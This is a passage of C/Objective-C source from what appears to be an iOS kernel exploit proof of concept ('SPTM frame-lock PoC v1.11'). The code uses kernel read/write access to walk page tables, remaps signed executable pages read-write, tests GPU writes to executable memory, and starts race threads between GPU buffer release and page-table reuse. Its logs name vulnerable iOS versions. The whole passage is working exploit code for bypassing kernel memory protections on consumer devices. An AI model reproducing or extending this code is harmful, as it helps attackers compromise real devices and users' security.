    atomic_store_explicit(&gFL_DebugReady, 0, memory_order_release);
    if (gFL_DebugPlainMap) {
        munmap(gFL_DebugPlainMap, gFL_DebugSize);
        gFL_DebugPlainMap = NULL;
    }
    if (gFL_DebugRWMap) {
        munmap(gFL_DebugRWMap, gFL_DebugSize);
        gFL_DebugRWMap = NULL;
    }
    if (gFL_DebugMap) {
        munmap(gFL_DebugMap, gFL_DebugSize);
        gFL_DebugMap = NULL;
    }
    if (gFL_DebugBuf) {
        free(gFL_DebugBuf);
        gFL_DebugBuf = NULL;
    }
    if (gFL_DebugFd >= 0) {
        close(gFL_DebugFd);
        gFL_DebugFd = -1;
    }
    if (gFL_DebugPath[0]) {
        unlink(gFL_DebugPath);
        gFL_DebugPath[0] = 0;
    }
    gFL_DebugSize = 0;
}

static void fl_krw_start(void)
{
    memset(&gFLKRW, 0, sizeof(gFLKRW));
    if (!krw_is_ready() || getpagesize() != 0x4000) {
        fl_log("krw telemetry unavailable (not ready or non-16K pages)");
        return;
    }
    if (!fl_krw_load_papt()) {
        fl_log("krw telemetry unavailable: PAPT aperture table load failed");
        return;
    }
    if (!fl_krw_init_pmap()) {
        fl_log("krw telemetry unavailable: self pmap walk failed");
        return;
    }
    gFLKRW.active = 1;
    fl_log("krw telemetry active: va_bits=%u slide=0x%llx "
           "pmap=0x%llx root=0x%llx/0x%llx papt_ranges=%u",
           gFLKRW.va_bits, gFLKRW.slide, gFLKRW.pmap,
           gFLKRW.root_va, gFLKRW.root_pa, gFLKRW.npapt);
    (void)fl_krw_init_fte();
}

static void fl_krw_sample_twigs(void)
{
    if (atomic_load_explicit(&gFL_V40DiagMode, memory_order_relaxed)) return;
    if (!gFLKRW.active || !gPTBase || !gTwigSpan) return;
    static unsigned long sample_calls;
    uint64_t cur[FL_KRW_TWIG_MAX] = {0};
    uint8_t types[FL_KRW_TWIG_MAX] = {0};
    bool anomaly = false;
    sample_calls++;
    for (unsigned k = 0; k < FL_KRW_TWIG_MAX; k++) {
        uint64_t va = (uint64_t)(gPTBase + (size_t)k * gTwigSpan);
        uint64_t l3 = 0;
        if (fl_krw_find_leaf_table(va, NULL, &l3) && l3) {
            cur[k] = l3;
            if (gFLKRW.last_l3[k] && gFLKRW.last_l3[k] != l3)
                gFLKRW.l3_changes++;
            gFLKRW.last_l3[k] = l3;
            if (gFLKRW.fte_ready) {
                uint8_t t = 0;
                if (fl_krw_fte_read(l3, &t, NULL, NULL)) {
                    types[k] = t;
                    if (gFLKRW.last_l3_type[k] &&
                        gFLKRW.last_l3_type[k] != t)
                        gFLKRW.l3_type_changes++;
                    gFLKRW.last_l3_type[k] = t;
                    if (t != 0x14) {
                        // A leaf table reachable from a valid parent TTE
                        // should be XNU_PAGE_TABLE. Re-walk and re-read to
                        // rule out sampling during teardown.
                        uint64_t l3b = 0;
                        uint8_t t2 = 0;
                        bool okb = fl_krw_find_leaf_table(va, NULL, &l3b) &&
                                   l3b && fl_krw_fte_read(l3b, &t2, NULL, NULL);
                        if (okb && l3b == l3 && t2 != 0x14) {
                            gFLKRW.l3_type_anomalies++;
                            anomaly = true;
                            fl_log("krw l3 ANOMALY twig=%u va=0x%llx "
                                   "l3=0x%llx type=0x%02x recheck=0x%02x "
                                   "count=%lu", k, va, l3, t, t2,
                                   gFLKRW.l3_type_anomalies);
                        }
                    }
                }
            }
        }
    }
    if ((sample_calls % 10) != 0 && !anomaly) return;
    fl_log("krw l3=[0x%llx,0x%llx,0x%llx,0x%llx] l3_changes=%u "
           "l3_type_anomalies=%lu",
           cur[0], cur[1], cur[2], cur[3], gFLKRW.l3_changes,
           gFLKRW.l3_type_anomalies);
    if (gFLKRW.fte_ready) {
        fl_log("krw fte fileType=0x%02x fileTypeChanges=%lu "
               "l3Types=[0x%02x,0x%02x,0x%02x,0x%02x] l3TypeChanges=%lu "
               "l3_type_anomalies=%lu",
               gFLKRW.last_file_type < 0 ? 0xff : gFLKRW.last_file_type,
               gFLKRW.file_type_changes,
               types[0], types[1], types[2], types[3],
               gFLKRW.l3_type_changes, gFLKRW.l3_type_anomalies);
    }
}

#else

static void fl_krw_start(void) { }
static void fl_krw_sample_twigs(void) { }
static void fl_krw_check_file_ptes(void) { }
static void fl_krw_probe_retype_paths(void) { }
static void fl_krw_probe_debug_retype(void) { }
static bool fl_krw_setup_debug_race(void) { return false; }
static void fl_krw_cleanup_debug_race(void) { }
static void fl_phase4_fte_probe(void) { }
static bool fl_v40_krw_active(void) { return false; }
static bool fl_v40_fte_raw(uint64_t pa, uint64_t *lo, uint64_t *hi)
{ (void)pa; (void)lo; (void)hi; return false; }

#endif /* SPTM_FL_HAVE_TERMINUS */

static unsigned long fl_helper_total_iters(void)
{
    if (!gFL_HelperShared) return 0;
    unsigned long total = 0;
    for (int i = 0; i < 4; i++)
        total += atomic_load_explicit(&gFL_HelperShared->iters[i],
                                      memory_order_relaxed);
    return total;
}

// ---------------------------------------------------------------------------
// Entry point
// ---------------------------------------------------------------------------

int sptm_framelock_poc_run(sptm_fl_log_cb logger, int seconds)
{
    gFL_Logger = logger;
    fl_stage_trace_write("stage=v1.11-run-start");
    atomic_store(&gFL_Stop, 0);
    atomic_store(&gFL_Anomalies, 0);
    for (int i = 0; i < 4; i++) atomic_store(&gFL_Iters[i], 0);
    for (int i = 0; i < 2; i++) {
        atomic_store(&gFL_FileStable[i], 0);
        atomic_store(&gFL_FileRxVa[i], 0);
        atomic_store(&gFL_FileRwVa[i], 0);
        atomic_store(&gFL_FileGen[i], 0);
    }
    gFL_PteChecks = 0;
    gFL_PteValid = 0;
    atomic_store(&gFL_FileMapErrLogged, 0);
    atomic_store(&gFL_NoCopyIters, 0);
    atomic_store(&gFL_NoCopyReclaims, 0);
    atomic_store(&gFL_NoCopyErrLogged, 0);
    atomic_store(&gFL_ReuseChecks, 0);
    atomic_store(&gFL_ReuseValid, 0);
    atomic_store(&gFL_ReuseL3Hits, 0);
    atomic_store(&gFL_ReuseDataHits, 0);
    atomic_store(&gFL_ReuseMissSlot, 0);
    atomic_store(&gFL_ReuseMissTwig, 0);
    atomic_store(&gFL_ReuseHitLogs, 0);
    atomic_store(&gFL_FileGpuIters, 0);
    atomic_store(&gFL_FileGpuErrLogged, 0);
    atomic_store(&gFL_DebugFaultIters, 0);
    atomic_store(&gFL_DebugSignalHits, 0);
    atomic_store(&gFL_DebugPwriteIters, 0);
    atomic_store(&gFL_DebugGpuIters, 0);
    atomic_store(&gFL_DebugGpuErrLogged, 0);
    atomic_store(&gFL_DebugPhase, 0);
    atomic_store(&gFL_DebugPhaseCycles, 0);
    atomic_store(&gFL_DebugRawVA, 0);
    atomic_store(&gFL_GpuPrimed, 0);
    atomic_store(&gFL_GpuReleased, 0);
    atomic_store(&gFL_RawProbes, 0);
    atomic_store(&gFL_RawMagic, 0);
    atomic_store(&gFL_RawZero, 0);
    atomic_store(&gFL_RawOther, 0);
    atomic_store(&gFL_RawStale, 0);
    atomic_store(&gFL_GpuDeallocs, 0);
    atomic_store(&gFL_RawErrLogged, 0);
    atomic_store(&gFL_Phase4FteLogged, 0);
    atomic_store(&gFL_StaleVA, 0);
    atomic_store(&gFL_StaleDetachNs, 0);
    atomic_store(&gFL_StaleCycle, 0);
    atomic_store(&gFL_StaleMagic, FL_STALE_MAGIC);
    atomic_store(&gFL_StaleCycles, 0);
    atomic_store(&gFL_StaleDetachAttempts, 0);
    atomic_store(&gFL_StaleDetachOK, 0);
    atomic_store(&gFL_StaleDetachErr, 0);
    atomic_store(&gFL_StaleDetachUnsupportedLogged, 0);
    atomic_store(&gFL_StaleRawProbes, 0);
    atomic_store(&gFL_StaleRawMagic, 0);
    atomic_store(&gFL_StaleRawZero, 0);
    atomic_store(&gFL_StaleRawMarker, 0);
    atomic_store(&gFL_StaleRawData, 0);
    atomic_store(&gFL_StaleRawPte, 0);
    atomic_store(&gFL_StaleRawOther, 0);
    atomic_store(&gFL_StaleRawMixed, 0);
    atomic_store(&gFL_StaleRawNew, 0);
    atomic_store(&gFL_StaleProbeErr, 0);
    atomic_store(&gFL_StaleProbeErrLogged, 0);
    atomic_store(&gFL_StaleMarkerAllocs, 0);
    atomic_store(&gFL_StaleTwigAllocs, 0);
    atomic_store(&gFL_StaleVictimDeallocs, 0);
    atomic_store(&gFL_StaleNewDeallocs, 0);
    atomic_store(&gFL_StaleReplaceAttempts, 0);
    atomic_store(&gFL_StaleReplaceOK, 0);
    atomic_store(&gFL_StaleReplaceFail, 0);
    atomic_store(&gFL_StaleOldDeallocAtReplace, 0);
    atomic_store(&gFL_StaleOldDeallocPhase1, 0);
    atomic_store(&gFL_StaleOldDeallocAtRelease, 0);
    atomic_store(&gFL_StaleReplaceUnsupportedLogged, 0);
    atomic_store(&gFL_StaleFirstMarkerUs, UINT64_MAX);
    atomic_store(&gFL_StaleFirstDataUs, UINT64_MAX);
    atomic_store(&gFL_StaleFirstPteUs, UINT64_MAX);
    atomic_store(&gFL_StaleFirstZeroUs, UINT64_MAX);
    atomic_store(&gFL_StaleFirstOtherUs, UINT64_MAX);
    atomic_store(&gFL_StaleStrategy, 0);
    atomic_store(&gFL_StalePhase, 0);
    atomic_store(&gFL_V40DiagMode, 0);
    atomic_store(&gFL_StaleVA2, 0);
    atomic_store(&gFL_StaleVA2Probes, 0);
    atomic_store(&gFL_StaleVA2New, 0);
    atomic_store(&gFL_StaleVA2Other, 0);
    atomic_store(&gFL_StaleVA2Logs, 0);
    atomic_store(&gFL_StaleSpan, 0);
    atomic_store(&gFL_StalePageSize, 0);
    atomic_store(&gFL_StaleProbeIdx, 0);
    atomic_store(&gFL_StaleProbePageLogs, 0);
    atomic_store(&gFL_SafeExecValid, 0);
    gFL_SafeExecPath[0] = 0;
    for (int i = 0; i < FL_V38_STRATS; i++) {
        atomic_store(&gFL_S38Raw[i], 0);
        atomic_store(&gFL_S38Magic[i], 0);
        atomic_store(&gFL_S38Zero[i], 0);
        atomic_store(&gFL_S38Rec[i], 0);
        atomic_store(&gFL_S38Data[i], 0);
        atomic_store(&gFL_S38Pte[i], 0);
        atomic_store(&gFL_S38Other[i], 0);
        atomic_store(&gFL_S38New[i], 0);
        atomic_store(&gFL_S38MadvErrLogged[i], 0);
    }
    for (int i = 0; i < FL_V38_PHASES; i++) {
        atomic_store(&gFL_P38Raw[i], 0);
        atomic_store(&gFL_P38Magic[i], 0);
        atomic_store(&gFL_P38Zero[i], 0);
        atomic_store(&gFL_P38Rec[i], 0);
        atomic_store(&gFL_P38Data[i], 0);
        atomic_store(&gFL_P38Pte[i], 0);
        atomic_store(&gFL_P38Other[i], 0);
        atomic_store(&gFL_P38New[i], 0);
    }
    atomic_store(&gFL_DebugReady, 0);
    for (int i = 0; i < 16; i++) atomic_store(&gFL_GPUSlotBusy[i], 0);
    for (int i = 0; i < 2; i++) atomic_store(&gFL_GPUReclaimLock[i], 0);

    NSString *build = @"?";
    BOOL vuln = fl_version_is_vulnerable(&build);
    fl_log("SPTM frame-lock acquire/type PoC v1.11 (carrier-safe: deinit "
           "Terminus; batch anon/leaf frame-recycle probe + safe staged GPU "
           "pin/release probe that inspects the released frame FTE and tests "
           "immediate leaf-table reuse via Terminus; then GPU buffer "
           "release/unpin racing canary twig leaf-table allocation; live "
           "27.0-27.3.x; fixed 27.4 beta)");
    fl_log("build=%s vulnerable-window=%s",
           build.UTF8String, vuln ? "YES" : "NO/unknown");
    if (gFL_HelperShared)
        fl_log("cross-pmap helper processes: %d (file retype + twig churn)",
               gFL_NHelpers);

    gPageSize = (size_t)getpagesize();
    if (gPageSize == 0) gPageSize = 0x4000;
    gTwigSpan = 2048u * gPageSize; // one leaf table = 2048 PTEs

    // Alias backing files (one per worker to avoid cross-worker false alarms).
    int fds[2] = {-1, -1};
    for (int k = 0; k < 2; k++) {
        NSString *tmpPath = [NSTemporaryDirectory()
            stringByAppendingPathComponent:@"sptm-fl-XXXXXX"];
        char *tmpl = strdup(tmpPath.fileSystemRepresentation);
        fds[k] = tmpl ? mkstemp(tmpl) : -1;
        if (fds[k] >= 0) unlink(tmpl);
        free(tmpl);
        if (fds[k] < 0) {
            fl_log("mkstemp failed errno=%d path=%s",
                   errno, tmpPath.UTF8String);
        } else {
            (void)ftruncate(fds[k], (off_t)gPageSize);
        }
    }
    struct alias_ctx actx0 = {
        .fd = fds[0], .bytes = (unsigned)gPageSize, .seed = 1
    };
    struct alias_ctx actx1 = {
        .fd = fds[1], .bytes = (unsigned)gPageSize, .seed = 3
    };

    // Reserve a twig-aligned VA arena for leaf-table churn workers:
    // twig 0/1 = paired twig groups; twig 2..5 = unsynchronized twig races;
    // twig 8..71 = v1.11 same-thread leaf-table reclaim bursts.
    const unsigned arenaTwigs = 72;
    gPTSpan = (size_t)arenaTwigs * gTwigSpan;
    void *rawArena = mmap(NULL, gPTSpan + gTwigSpan, PROT_NONE,
                          MAP_PRIVATE | MAP_ANON, -1, 0);
    if (rawArena == MAP_FAILED) {
        gPTBase = NULL;
        fl_log("twig arena reserve failed errno=%d", errno);
    } else {
        uintptr_t raw = (uintptr_t)rawArena;
        uintptr_t aligned =
            (raw + gTwigSpan - 1) & ~(uintptr_t)(gTwigSpan - 1);
        if (aligned > raw)
            munmap((void *)raw, aligned - raw);
        uintptr_t end = raw + gPTSpan + gTwigSpan;
        if (end > aligned + gPTSpan)
            munmap((void *)(aligned + gPTSpan),
                   end - (aligned + gPTSpan));
        gPTBase = (uint8_t *)aligned;
        fl_log("twig arena: base=%p twig=%zu KiB twigs=%u page=%zu",
               gPTBase, gTwigSpan / 1024u, arenaTwigs, gPageSize);
    }

    // Fixed VA arena for controlled no-copy MTLBuffer slots (8 per worker).
    gFL_GPUArena = mmap(NULL, 16u * gPageSize, PROT_NONE,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
    if (gFL_GPUArena == MAP_FAILED) {
        gFL_GPUArena = NULL;
        fl_log("gpu slot arena reserve failed errno=%d", errno);
    } else {
        fl_log("gpu slot arena: base=%p slots=16 page=%zu",
               gFL_GPUArena, gPageSize);
    }

    // Find a signed __TEXT page for the RX/RW retype worker.
    NSString *exe = [NSBundle mainBundle].executablePath;
    if (!exe.length) {
        char pathBuf[PATH_MAX] = {0};
        if (_NSGetExecutablePath(pathBuf, (uint32_t[]){ sizeof(pathBuf) }) == 0)
            exe = [NSString stringWithUTF8String:pathBuf];
    }
    if (exe.length) {
        strlcpy(gFL_ExePath, exe.fileSystemRepresentation, sizeof(gFL_ExePath));
        gFL_SignedFileOff = fl_find_signed_page_offset(gFL_ExePath);
        if (gFL_SignedFileOff >= 0) {
            int tfd = open(gFL_ExePath, O_RDONLY);
            int rxOk = 0, rwOk = 0, rxErr = 0, rwErr = 0;
            if (tfd >= 0) {
                uint8_t *trx = mmap(NULL, gPageSize, PROT_READ | PROT_EXEC,
                                    MAP_PRIVATE, tfd, gFL_SignedFileOff);
                if (trx != MAP_FAILED) {
                    volatile uint8_t x = trx[0]; (void)x; rxOk = 1;
                    munmap(trx, gPageSize);
                } else rxErr = errno;
                uint8_t *trw = mmap(NULL, gPageSize, PROT_READ | PROT_WRITE,
                                    MAP_PRIVATE, tfd, gFL_SignedFileOff);
                if (trw != MAP_FAILED) {
                    volatile uint8_t x = trw[gPageSize / 2]; (void)x; rwOk = 1;
                    munmap(trw, gPageSize);
                } else rwErr = errno;
            }
            fl_log("signed file page: %s off=0x%llx rx=%s rw=%s",
                   gFL_ExePath, (unsigned long long)gFL_SignedFileOff,
                   rxOk ? "ok" : (rxErr ? strerror(rxErr) : "fail"),
                   rwOk ? "ok" : (rwErr ? strerror(rwErr) : "fail"));
            if (rxOk && rwOk && tfd >= 0) {
                gFL_SignedFileFd = tfd;
                atomic_store_explicit(&gFL_SignedFileReady, 1,
                                      memory_order_release);
            } else if (tfd >= 0) {
                close(tfd);
            }
        } else {
            fl_log("signed file page: no executable __TEXT page in %s",
                   gFL_ExePath);
        }
    } else {
        fl_log("signed file page: executable path unavailable");
    }

#ifndef SPTM_FRAMELOCK_TWIG_ONLY
    gMTLDevice = MTLCreateSystemDefaultDevice();
    if (!gMTLDevice)
        fl_log("Metal device unavailable; GPU worker disabled");
#else
    gMTLDevice = nil;
#endif

    bool gpu_exec_copy_ok = true;
    // Optional read-only Terminus KRW page-table telemetry probe.
    fl_krw_start();
#if SPTM_FL_HAVE_TERMINUS
#if !SPTM_FRAMELOCK_SKIP_PROBES
    fl_krw_probe_retype_paths();
    fl_krw_probe_debug_retype();
    fl_krw_probe_signed_pwrite();
#endif
/* Always set up the debug-flagged race mapping when Terminus is available. */
    (void)fl_krw_setup_debug_race();
#if !SPTM_FRAMELOCK_SKIP_PROBES
    fl_krw_probe_debug_rw_type();
#endif
    if (gFLKRW.active && gPTBase) {
        uint8_t *probe = mmap(gPTBase, gPageSize, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (probe != MAP_FAILED) {
            const uint64_t marker = 0x46524d4c4f434b34ULL;
            *(volatile uint64_t *)(probe + 0x300) = marker;
            fl_barrier();
            (void)fl_krw_probe_address((uint64_t)(probe + 0x300), marker);
        }
        (void)mmap(gPTBase, gPageSize, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        // The probe touched twig 0; twig workers will reuse it.
    }
    if (gMTLDevice && !gFLGMMU) {
        NSUInteger gmmuScratch = gFL_DebugSize ? gFL_DebugSize
                                               : (gPageSize ? gPageSize * 4 : 65536);
        if (gmmuScratch < 2u * 1024u * 1024u)
            gmmuScratch = 2u * 1024u * 1024u;
        gFLGMMU = [[FLGMMUProbe alloc] init];
        NSError *gerr = nil;
        if (![gFLGMMU setupWithDevice:gMTLDevice
                        scratchBytes:gmmuScratch
                               error:&gerr]) {
            fl_log("GMMU raw probe setup failed: %s",
                   gerr ? gerr.localizedDescription.UTF8String : "?");
            gFLGMMU = nil;
        } else {
            fl_log("GMMU raw probe ready (MTL4 argument table)");
        }
    }
#if !SPTM_FRAMELOCK_SKIP_PROBES
    gpu_exec_copy_ok = fl_krw_probe_gpu_exec();
#endif
#if SPTM_FRAMELOCK_LOCKWORD_PROBE
    fl_lockword_probe();
#endif
#if SPTM_FRAMELOCK_TPRO_PROBE
    fl_tpro_probe();
#endif
#if !SPTM_FRAMELOCK_DEBUG_RACE && !SPTM_FRAMELOCK_SKIP_RECYCLE_PROBES
    fl_krw_probe_frame_recycle();
    fl_krw_probe_gpu_release_reuse();
#endif
#if !SPTM_FRAMELOCK_KEEP_TERMINUS
    if (gFLKRW.active) {
        fl_log("Terminus deinitialized before race (carrier-safe)");
        (void)krw_deinit();
        gFLKRW.active = 0;
    }
#endif
#endif

    if (gMTLDevice && !gFLGMMU) {
        NSUInteger gmmuScratch = gFL_DebugSize ? gFL_DebugSize
                                               : (gPageSize ? gPageSize * 4 : 65536);
        if (gmmuScratch < 2u * 1024u * 1024u)
            gmmuScratch = 2u * 1024u * 1024u;
        gFLGMMU = [[FLGMMUProbe alloc] init];
        NSError *gerr = nil;
        if (![gFLGMMU setupWithDevice:gMTLDevice
                        scratchBytes:gmmuScratch
                               error:&gerr]) {
            fl_log("GMMU raw probe setup failed: %s",
                   gerr ? gerr.localizedDescription.UTF8String : "?");
            gFLGMMU = nil;
        } else {
            fl_log("GMMU raw probe ready (MTL4 argument table)");
        }
    }

#if SPTM_FRAMELOCK_DMAP_TYPE_PROBE
    fl_dmap_type_probe();
#endif

#if !SPTM_FRAMELOCK_KEEP_TERMINUS && SPTM_FL_HAVE_TERMINUS && !SPTM_FRAMELOCK_SKIP_GPU_TESTS
#ifdef SPTM_FRAMELOCK_STATIC_ONLY
    fl_log("STATIC-ONLY build: stopping after static GPU write tests");
#endif
    fl_install_sigbus_recovery();
    if (gpu_exec_copy_ok && !fl_v40_krw_active()) {
        gpu_exec_copy_ok = fl_gpu_exec_write_test();
        if (gpu_exec_copy_ok)
            fl_gpu_rw_alias_write_test();
        if (gpu_exec_copy_ok)
            fl_gpu_anon_rx_write_test();
        if (gpu_exec_copy_ok)
            fl_gpu_debug_write_tests();
        if (gpu_exec_copy_ok)
            fl_dbg_refault_static_probe();
    }
#endif

    if (!gpu_exec_copy_ok) {
        fl_log("gpu-exec copy failed: stopping before 30s race");
        fl_krw_cleanup_debug_race();
        if (fds[0] >= 0) close(fds[0]);
        if (fds[1] >= 0) close(fds[1]);
        if (gFL_SignedFileFd >= 0) {
            close(gFL_SignedFileFd);
            gFL_SignedFileFd = -1;
        }
        if (gPTBase) munmap(gPTBase, gPTSpan);
        gPTBase = NULL;
        if (gFL_GPUArena) {
            munmap(gFL_GPUArena, 16u * gPageSize);
            gFL_GPUArena = NULL;
        }
        gMTLDevice = nil;
        fl_log("=== aborted early: executable copy failed ===");
        gFL_Logger = NULL;
        return 0;
    }

#ifdef SPTM_FRAMELOCK_STATIC_ONLY
    fl_log("=== static GPU tests complete; race skipped (static-only build) ===");
    fl_krw_cleanup_debug_race();
    if (fds[0] >= 0) close(fds[0]);
    if (fds[1] >= 0) close(fds[1]);
    if (gFL_SignedFileFd >= 0) {
        close(gFL_SignedFileFd);
        gFL_SignedFileFd = -1;
    }
    if (gPTBase) munmap(gPTBase, gPTSpan);
    gPTBase = NULL;
    if (gFL_GPUArena) {
        munmap(gFL_GPUArena, 16u * gPageSize);
        gFL_GPUArena = NULL;
    }
    gMTLDevice = nil;
    gFL_Logger = NULL;
    return 0;
#endif

#if (SPTM_FRAMELOCK_TPRO_PROBE || SPTM_FRAMELOCK_LOCKWORD_PROBE) && SPTM_FRAMELOCK_PROBE_ONLY && !SPTM_FRAMELOCK_DEBUG_RACE
    fl_log("v1.11 probe-only: skipping race workers");
    fl_krw_cleanup_debug_race();
    if (fds[0] >= 0) close(fds[0]);
    if (fds[1] >= 0) close(fds[1]);
    if (gFL_SignedFileFd >= 0) {
        close(gFL_SignedFileFd);
        gFL_SignedFileFd = -1;
    }
    if (gPTBase) munmap(gPTBase, gPTSpan);
    gPTBase = NULL;
    if (gFL_GPUArena) {
        munmap(gFL_GPUArena, 16u * gPageSize);
        gFL_GPUArena = NULL;
    }
    gMTLDevice = nil;
    fl_log("=== lockword probe complete, anomalies=%lu ===",
           atomic_load(&gFL_Anomalies));
    gFL_Logger = NULL;
    return 0;
#endif

    static struct fl_barrier twigBar[2];
    static struct fl_barrier fileBar;
    fl_barrier_init(&twigBar[0], 2);
    fl_barrier_init(&twigBar[1], 2);
    fl_barrier_init(&fileBar, 2);

    struct twig_ctx tctx[4] = {
        { .offset = 0,
          .seed = 2, .barrier = &twigBar[0] },
        { .offset = gPageSize,
          .seed = 4, .barrier = &twigBar[0] },
        { .offset = gTwigSpan,
          .seed = 6, .barrier = &twigBar[1] },
        { .offset = gTwigSpan + gPageSize,
          .seed = 8, .barrier = &twigBar[1] },
    };
    struct gpu_ctx gctx[2] = {
        { .index = 0, .reclaimOffset = 2u * gTwigSpan },
        { .index = 1, .reclaimOffset = 3u * gTwigSpan },
    };
    struct nocopy_ctx nctx[2] = { { .index = 0 }, { .index = 1 } };
    struct filegpu_ctx fgctx[2] = { { .index = 0 }, { .index = 1 } };
    struct file_ctx fctx[2] = {
        { .seed = 1, .index = 0, .fd = gFL_SignedFileFd,
          .barrier = &fileBar },
        { .seed = 2, .index = 1, .fd = gFL_SignedFileFd,
          .barrier = &fileBar },
    };

    if (gFL_HelperShared)
        atomic_store_explicit(&gFL_HelperShared->start, 1, memory_order_release);

    fl_install_sigbus_recovery();

    pthread_t threads[24];
    int nthreads = 0;
    int debugFocused = atomic_load_explicit(&gFL_DebugReady,
                                             memory_order_acquire) != 0;
#if SPTM_FRAMELOCK_DEBUG_RACE
    if (gFL_DebugReady && gFL_DebugMap && gFL_DebugRWMap &&
        gFL_DebugPlainMap && gFLGMMU && gMTLDevice) {
        fl_log("v1.11 post-retype GPU pin vs CPU debug refault mode "
               "(Terminus deinitialized)");
#if SPTM_FRAMELOCK_DEBUG_FSWEEP
        fl_log("v1.11 fsweep: GPU commit first vs delayed CPU pwrite on plain map");
        pthread_create(&threads[nthreads++], NULL, dbg_fs_cpu_worker, NULL);
        pthread_create(&threads[nthreads++], NULL, dbg_fs_gpu_worker, NULL);
#elif SPTM_FRAMELOCK_DEBUG_DMAP
        fl_log("v1.11 dmap-sweep: GPU pin vs delayed pwrite retype on debug map");
        pthread_create(&threads[nthreads++], NULL, dbg_dmap_cpu_worker, NULL);
        pthread_create(&threads[nthreads++], NULL, dbg_dmap_gpu_worker, NULL);
#elif SPTM_FRAMELOCK_DEBUG_V53
        fl_log("v1.11 v53-style debug-map GPU pin vs pwrite/refault race");
        for (int k = 0; k < 3; k++)
            pthread_create(&threads[nthreads++], NULL, dbg_v53_retype_worker,
                           NULL);
        pthread_create(&threads[nthreads++], NULL, dbg_v53_gpu_worker, NULL);
#elif SPTM_FRAMELOCK_DEBUG_SWEEP
        fl_log("v1.11 DEBUG_SWEEP: lockstep GPU-pin vs delayed CPU debug refault");
        pthread_create(&threads[nthreads++], NULL, dbg_sweep_cpu_worker, NULL);
        pthread_create(&threads[nthreads++], NULL, dbg_sweep_gpu_worker, NULL);
#else
        pthread_create(&threads[nthreads++], NULL,
                       dbg_post_retype_cpu_worker, NULL);
        pthread_create(&threads[nthreads++], NULL,
                       dbg_post_retype_gpu_worker, NULL);
#endif
        (void)debugFocused; (void)actx0; (void)actx1; (void)tctx;
        (void)gctx; (void)nctx; (void)fgctx; (void)fctx;
    } else {
        fl_log("v1.11 DEBUG_RACE aborted: debug setup incomplete ready=%d "
               "map=%d rw=%d plain=%d gmmu=%d mtl=%d",
               gFL_DebugReady ? 1 : 0, gFL_DebugMap ? 1 : 0,
               gFL_DebugRWMap ? 1 : 0, gFL_DebugPlainMap ? 1 : 0,
               gFLGMMU ? 1 : 0, gMTLDevice ? 1 : 0);
    }
#else
#ifdef SPTM_FRAMELOCK_UNPIN_RACE
    if (gPTBase && gTwigSpan && gFLGMMU && gMTLDevice) {
#if SPTM_FRAMELOCK_PROBE_ONLY
        fl_log("v1.11 probe-only: GPU unpin/leaf-table race DISABLED");
#else
        pthread_create(&threads[nthreads++], NULL, unpin_gpu_worker, NULL);
        static struct canary_ctx v67can[8];
        for (int k = 0; k < 4; k++) {
            for (int role = 0; role < 2; role++) {
                struct canary_ctx *c = &v67can[k * 2 + role];
                c->twig_off = (size_t)(8 + k) * gTwigSpan;
                c->seed = (unsigned)(k * 2 + role + 101);
                c->role = role;
                c->barrier = NULL;
                pthread_create(&threads[nthreads++], NULL,
                               canary_pair_worker, c);
            }
        }
        fl_log("v1.11 GPU unpin/free vs leaf-table canary race mode");
#endif
        (void)debugFocused; (void)actx0; (void)actx1; (void)tctx;
        (void)gctx; (void)nctx; (void)fgctx; (void)fctx;
    } else
#endif
#ifdef SPTM_FRAMELOCK_TWIG_ONLY
    if (gPTBase && gTwigSpan) {
        static struct fl_barrier canBar[4];
        static struct canary_ctx canCtx[8];
        for (int k = 0; k < 4; k++) {
            fl_barrier_init(&canBar[k], 2);
            for (int role = 0; role < 2; role++) {
                struct canary_ctx *c = &canCtx[k * 2 + role];
                c->twig_off = (size_t)k * gTwigSpan;
                c->seed = (unsigned)(k * 2 + role + 17);
                c->role = role;
                c->barrier = &canBar[k];
                pthread_create(&threads[nthreads++], NULL, canary_pair_worker,
                               c);
            }
        }
        static struct twig_race_ctx v60trctx[2];
        for (int k = 0; k < 2; k++) {
            v60trctx[k].offset = (size_t)(4 + k) * gTwigSpan;
            v60trctx[k].seed = (unsigned)(k + 61);
            v60trctx[k].delay_us = (unsigned long)(k * 5);
            pthread_create(&threads[nthreads++], NULL, twig_race_worker,
                           &v60trctx[k]);
        }
        fl_log("v1.11 twig canary race mode: MAP_TABLE/UNMAP_TABLE "
               "leaf-table churn");
        (void)debugFocused; (void)actx0; (void)actx1; (void)tctx;
        (void)gctx; (void)nctx; (void)fgctx; (void)fctx;
    } else
#endif
#if SPTM_FL_HAVE_TERMINUS
    if (gFL_DebugReady && gFL_DebugMap && gFL_DebugRWMap &&
        gFL_DebugPlainMap && gFLGMMU && gMTLDevice) {
        fl_log("v1.11 separate-VMA race mode: GPU plain-RW pin vs CPU debug refault");
        pthread_create(&threads[nthreads++], NULL, dbg_page_retype_worker,
                       NULL);
        pthread_create(&threads[nthreads++], NULL, dbg_page_gpu_worker,
                       (void *)(intptr_t)0);
        (void)debugFocused; (void)actx0; (void)actx1; (void)tctx;
        (void)gctx; (void)nctx; (void)fgctx; (void)fctx;
    } else
#endif
    if (gPTBase && gTwigSpan && gFLGMMU && gMTLDevice) {
        if (fl_v40_krw_active())
            atomic_store_explicit(&gFL_V40DiagMode, 1, memory_order_relaxed);
        // v1.11 stale-GMMU + FTE diagnostic mode: one detach/reclaim GPU worker, one
        // 32-word MTL4 raw probe worker, four paired twig workers, and four
        // unsynchronized twig race workers for continuous page-table churn.
        pthread_create(&threads[nthreads++], NULL, stale_gpu_worker, NULL);
        pthread_create(&threads[nthreads++], NULL, stale_raw_worker, NULL);
        for (int k = 0; k < 4; k++)
            pthread_create(&threads[nthreads++], NULL, twig_worker, &tctx[k]);
        static struct twig_race_ctx v37trctx[4];
        for (int k = 0; k < 4; k++) {
            v37trctx[k].offset = (size_t)(2 + k) * gTwigSpan;
            v37trctx[k].seed = (unsigned)(k + 41);
            v37trctx[k].delay_us = (unsigned long)(k * 7);
            pthread_create(&threads[nthreads++], NULL, twig_race_worker,
                           &v37trctx[k]);
        }
        (void)debugFocused; (void)actx0; (void)actx1; (void)gctx;
        (void)nctx; (void)fgctx; (void)fctx;
    } else if (gPTBase && gTwigSpan && !debugFocused) {
        // Four barrier-synchronized twig pairs: one fault worker + one
        // teardown worker per pair, racing leaf-table deletion/retype
